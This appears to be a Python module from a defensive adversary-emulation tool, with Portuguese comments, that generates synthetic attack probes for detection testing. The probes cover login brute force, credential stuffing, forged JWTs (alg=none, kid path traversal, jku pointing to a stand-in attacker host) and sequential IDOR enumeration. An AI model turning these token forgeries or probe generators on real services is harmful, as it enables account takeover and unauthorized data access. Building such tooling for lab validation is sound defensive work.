"""
KestrelWard.Adversary: campanhas de abuso de autenticação e de API (Etapa 10).

Três técnicas, cada uma autorizada separadamente no grant assinado:

  - `auth_bruteforce`  : tentativas de login com senhas sintéticas contra UMA conta sintética, seguidas de
                         tentativas em várias contas sintéticas distintas (credential stuffing).
  - `jwt_forgery`      : JWTs forjados (alg=none, kid com travessia, jku apontando para chave do atacante) e
                         vários JWTs bem formados com assinatura inválida (para o backend rejeitar com 401).
  - `api_enumeration`  : leitura sequencial de IDs numéricos numa rota de objetos (IDOR/BOLA).

Segurança da prova:
  - Contas, senhas e tokens são SINTÉTICOS e marcados (`kw-synthetic-*`, domínio reservado `example.test`). Nada aqui
    tenta uma credencial real, e nenhum token é assinado com chave real.
  - O orçamento de requisições continua limitado pelo grant e pelo rate limit do ScopeGuard.
  - A prova roda no SEC ou no laboratório local (`lab_backend.py`), nunca em produção.

O resultado é medido no OCSF do DEFENSOR e no log de acessos do backend de laboratório (`auth_proof.py`).
"""

from __future__ import annotations

import base64
import json
from dataclasses import dataclass

AUTH_PROBE_PREFIX = "ab-"
SYNTHETIC_DOMAIN = "example.test"
AUTH_TECHNIQUES: tuple[str, ...] = ("auth_bruteforce", "jwt_forgery", "api_enumeration")


@dataclass(frozen=True)
class AuthProbe:
    """Uma requisição da campanha de abuso de autenticação/API."""

    probe_id: str
    technique: str
    method: str
    path: str
    rationale: str
    expected_signal: str
    json_body: dict[str, str] | None = None
    bearer: str | None = None


def _b64url(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def synthetic_jwt(header: dict, payload: dict, signature: str = "kw-synthetic-invalid-signature") -> str:
    """Monta um JWT SINTÉTICO (nunca assinado com chave real)."""
    return f"{_b64url(header)}.{_b64url(payload)}.{signature}"


def build_bruteforce(login_path: str, guesses: int = 16, stuffing_accounts: int = 6) -> tuple[AuthProbe, ...]:
    """Força bruta numa conta sintética, depois stuffing em contas sintéticas distintas."""
    probes: list[AuthProbe] = []
    for i in range(1, max(1, guesses) + 1):
        probes.append(
            AuthProbe(
                probe_id=f"{AUTH_PROBE_PREFIX}bf-{i:02d}",
                technique="auth_bruteforce",
                method="POST",
                path=login_path,
                rationale=f"Força bruta: palpite sintético {i} contra a mesma conta sintética.",
                expected_signal="KW-AUTH-BRUTEFORCE",
                json_body={"email": f"kw-synthetic-target@{SYNTHETIC_DOMAIN}", "password": f"kw-synthetic-guess-{i:02d}"},
            )
        )
    for i in range(1, max(0, stuffing_accounts) + 1):
        probes.append(
            AuthProbe(
                probe_id=f"{AUTH_PROBE_PREFIX}cs-{i:02d}",
                technique="auth_bruteforce",
                method="POST",
                path=login_path,
                rationale=f"Credential stuffing: conta sintética distinta {i}.",
                expected_signal="KW-AUTH-STUFFING",
                json_body={"email": f"kw-synthetic-user{i:02d}@{SYNTHETIC_DOMAIN}", "password": "kw-synthetic-leaked"},
            )
        )
    return tuple(probes)


def build_jwt_forgery(api_path: str, now_epoch: int, invalid_signatures: int = 6) -> tuple[AuthProbe, ...]:
    """JWTs estruturalmente forjados e JWTs bem formados com assinatura inválida."""
    payload = {"sub": "kw-synthetic-admin", "role": "admin", "iat": now_epoch - 60, "exp": now_epoch + 3600}
    # Primeiro os tokens bem formados com assinatura inválida: só o backend sabe que são falsos (401), e a borda
    # precisa inferir a forja pela repetição. Depois os forjados na estrutura, que a borda vê sozinha.
    probes: list[AuthProbe] = []
    for i in range(1, max(0, invalid_signatures) + 1):
        probes.append(
            AuthProbe(
                probe_id=f"{AUTH_PROBE_PREFIX}jwt-sig-{i:02d}",
                technique="jwt_forgery",
                method="GET",
                path=api_path,
                rationale=f"JWT bem formado com assinatura inválida {i} (o backend deve rejeitar com 401).",
                expected_signal="KW-AUTH-TOKEN-FORGERY",
                bearer=synthetic_jwt({"alg": "RS256", "typ": "JWT"}, {**payload, "jti": f"kw-synthetic-{i:02d}"}),
            )
        )
    probes += [
        AuthProbe(
            probe_id=f"{AUTH_PROBE_PREFIX}jwt-none",
            technique="jwt_forgery",
            method="GET",
            path=api_path,
            rationale="JWT sem assinatura (alg=none) declarando papel de administrador.",
            expected_signal="KW-AUTH-JWT-NONE",
            bearer=synthetic_jwt({"alg": "none", "typ": "JWT"}, payload, signature=""),
        ),
        AuthProbe(
            probe_id=f"{AUTH_PROBE_PREFIX}jwt-kid",
            technique="jwt_forgery",
            method="GET",
            path=api_path,
            rationale="kid com travessia de caminho (chave = /dev/null, assinatura previsível).",
            expected_signal="KW-AUTH-JWT-KID-INJECTION",
            bearer=synthetic_jwt({"alg": "HS256", "kid": "../../../../dev/null"}, payload),
        ),
        AuthProbe(
            probe_id=f"{AUTH_PROBE_PREFIX}jwt-jku",
            technique="jwt_forgery",
            method="GET",
            path=api_path,
            rationale="jku apontando para um JWKS do atacante (domínio reservado de exemplo).",
            expected_signal="KW-AUTH-JWT-KEY-INJECTION",
            bearer=synthetic_jwt({"alg": "RS256", "jku": f"https://attacker.{SYNTHETIC_DOMAIN}/jwks.json"}, payload),
        ),
    ]
    return tuple(probes)


def build_enumeration(objects_path: str, start_id: int = 1001, count: int = 32) -> tuple[AuthProbe, ...]:
    """Leitura sequencial de IDs: `objects_path` deve conter `{id}` (ex.: /api/orders/{id})."""
    if "{id}" not in objects_path:
        raise ValueError("objects_path precisa conter o marcador {id}, ex.: /api/orders/{id}")
    return tuple(
        AuthProbe(
            probe_id=f"{AUTH_PROBE_PREFIX}enum-{n:03d}",
            technique="api_enumeration",
            method="GET",
            path=objects_path.replace("{id}", str(start_id + n)),
            rationale=f"Enumeração sequencial: objeto {start_id + n}.",
            expected_signal="KW-API-ENUM",
        )
        for n in range(max(1, count))
    )


def json_body_bytes(probe: AuthProbe) -> bytes | None:
    """Corpo JSON da sonda (ou None)."""
    return None if probe.json_body is None else json.dumps(probe.json_body).encode("utf-8")
